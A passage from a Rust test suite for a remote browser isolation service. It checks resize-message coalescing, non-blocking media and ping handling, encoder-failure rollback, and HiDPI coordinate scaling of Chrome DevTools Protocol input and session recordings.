            device_pixel_ratio: Some(1.0),
        });
        if i == 0 {
            // While RPC #1 (80ms delay) is in flight, verify G-SEC-03 non-blocking:
            // Ping/Pong and 60 fps H.264 media frames must still flow immediately.
            tokio::time::sleep(Duration::from_millis(15)).await;
            session.send_input(RbiClientMessage::Ping { ts: Some(4242) });
            media_tx
                .send(GuestMediaAuFrame {
                    width: 960,
                    height: 600,
                    timestamp_ms: 26,
                    annex_b: SAMPLE_P_AU.to_vec(),
                })
                .await
                .unwrap();
            tokio::time::sleep(Duration::from_millis(25)).await;
            let in_flight_msgs = session.drain_buffer().await;
            assert!(
                in_flight_msgs
                    .iter()
                    .any(|m| matches!(m, RbiServerMessage::Pong { ts: 4242, .. })),
                "Pong must not stall while ResizeDisplay RPC is in flight: {in_flight_msgs:?}"
            );
            assert!(
                in_flight_msgs
                    .iter()
                    .any(|m| matches!(m, RbiServerMessage::H264Frame { timestamp_ms: 26, .. })),
                "H.264 media_rx must not stall while ResizeDisplay RPC is in flight"
            );
        }
    }

    // Wait for 500ms server cooldown + trailing RPC completion.
    tokio::time::sleep(Duration::from_millis(750)).await;
    let calls = resize_calls.lock().unwrap().clone();
    assert!(
        calls.len() <= 2,
        "expected <= 2 ResizeDisplay RPCs for 50-message burst, got {}: {calls:?}",
        calls.len()
    );
    assert_eq!(
        calls.last().copied(),
        Some((1600, 900)),
        "expected trailing coalesced ResizeDisplay to apply latest 1600x900: {calls:?}"
    );

    // Trigger simulated EncoderReconfigureFailed and verify rollback ResizeAck to 1600x900.
    let _ = session.drain_buffer().await;
    fail_next.store(true, std::sync::atomic::Ordering::SeqCst);
    tokio::time::sleep(Duration::from_millis(550)).await;
    session.send_input(RbiClientMessage::Resize {
        width: 1280,
        height: 720,
        device_pixel_ratio: Some(1.0),
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    let rollback_msgs = session.drain_buffer().await;
    assert!(
        rollback_msgs.iter().any(|m| matches!(
            m,
            RbiServerMessage::ResizeAck {
                width: 1600,
                height: 900,
                stream_width: 1600,
                stream_height: 900,
                ..
            }
        )),
        "expected rollback ResizeAck(1600x900) after EncoderReconfigureFailed: {rollback_msgs:?}"
    );

    session.revoke(SessionRevokeReason::AdminRevoked).await;
}

#[tokio::test]
async fn nt_res_10_hidpi_cdp_chromeless_and_recorder_pointer_scaling() {
    let (_dir, services) = make_services(true).await;
    let launcher = Arc::new(RecordingMockLauncher::new(true));
    let manager = RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "hidpi-user");
    let target = make_rbi_target("hidpi-app", "https://hidpi.example.com/");

    // Standard profile (1920x1080 cap) with 1280x720 CSS @ DPR 2.0 -> 1920x1080 @ effective_dpr 1.5.
    let sid = manager
        .create_session_with_dpr(
            &services,
            make_rbi_auth(user_id, "hidpi-user", target),
            None,
            None,
            Some((1280, 720)),
            Some(2.0),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let mut peer = launcher.take_peer(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();
    tokio::time::sleep(Duration::from_millis(60)).await;

    let initial_msgs = session.drain_buffer().await;
    assert!(
        initial_msgs.iter().any(|m| matches!(
            m,
            RbiServerMessage::ResizeAck {
                width: 1280,
                height: 720,
                stream_width: 1920,
                stream_height: 1080,
                effective_dpr,
            } if (*effective_dpr - 1.5).abs() < 1e-6
        )),
        "expected HiDPI ResizeAck(1280x720 -> 1920x1080 @ 1.5): {initial_msgs:?}"
    );

    // Click at bottom-right CSS corner (1280, 720).
    session.send_input(RbiClientMessage::MouseButton {
        x: 1280.0,
        y: 720.0,
        button: MouseButtonKind::Left,
        pressed: true,
        click_count: 1,
        modifiers: 0,
    });
    tokio::time::sleep(Duration::from_millis(50)).await;

    let mut saw_hidpi_metrics = false;
    let mut saw_window_bounds = false;
    let mut saw_css_click = false;
    while let Ok(raw) = peer.inbound_commands.try_recv() {
        let cmd: serde_json::Value = serde_json::from_str(&raw).unwrap();
        let method = cmd["method"].as_str().unwrap_or("");
        if method == "Browser.setWindowBounds" {
            saw_window_bounds = true;
        }
        if method == "Emulation.setDeviceMetricsOverride" {
            let p = &cmd["params"];
            if p["width"] == 1280
                && p["height"] == 720
                && p["deviceScaleFactor"] == 1.5
                && p["scale"] == 1.5
                && p["dontSetVisibleSize"] == true
                && p["mobile"] == false
            {
                saw_hidpi_metrics = true;
            }
        }
        // Under Emulation.setDeviceMetricsOverride(scale=1.5), Chromium divides
        // Input.dispatchMouseEvent coordinates by `scale`, so CdpDriver scales CSS (1280, 720)
        // by 1.5 -> (1920, 1080) to hit the exact CSS bottom-right corner 1:1.
        if method == "Input.dispatchMouseEvent"
            && cmd["params"]["type"] == "mousePressed"
            && cmd["params"]["x"] == 1920.0
            && cmd["params"]["y"] == 1080.0
        {
            saw_css_click = true;
        }
    }
    assert!(
        saw_hidpi_metrics,
        "expected Emulation.setDeviceMetricsOverride with HiDPI scale=1.5 and dontSetVisibleSize=true"
    );
    assert!(
        !saw_window_bounds,
        "Browser.setWindowBounds must never be called (would break chromeless --kiosk)"
    );
    assert!(
        saw_css_click,
        "expected Input.dispatchMouseEvent at exact CSS coords (1280, 720)"
    );

    session.revoke(SessionRevokeReason::AdminRevoked).await;
    let rec = wait_for_ended_recording(&services).await;
    let (data_bytes, _index_bytes) = read_recording_files(&services.recordings, &rec).await;
    let data_text = String::from_utf8(data_bytes).unwrap();
    let items: Vec<RemoteBrowserRecordingItem> = data_text
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();

    assert!(
        items.iter().any(|it| matches!(
            it,
            RemoteBrowserRecordingItem::Resize {
                width: 1920,
                height: 1080,
                ..
            }
        )),
        "expected recorder Resize(1920x1080): {items:?}"
    );
    assert!(
        items.iter().any(|it| matches!(
            it,
            RemoteBrowserRecordingItem::PointerInput {
                x: 1920,
                y: 1080,
                ..
            }
        )),
        "expected recorder PointerInput scaled to physical (1920, 1080): {items:?}"
    );
}
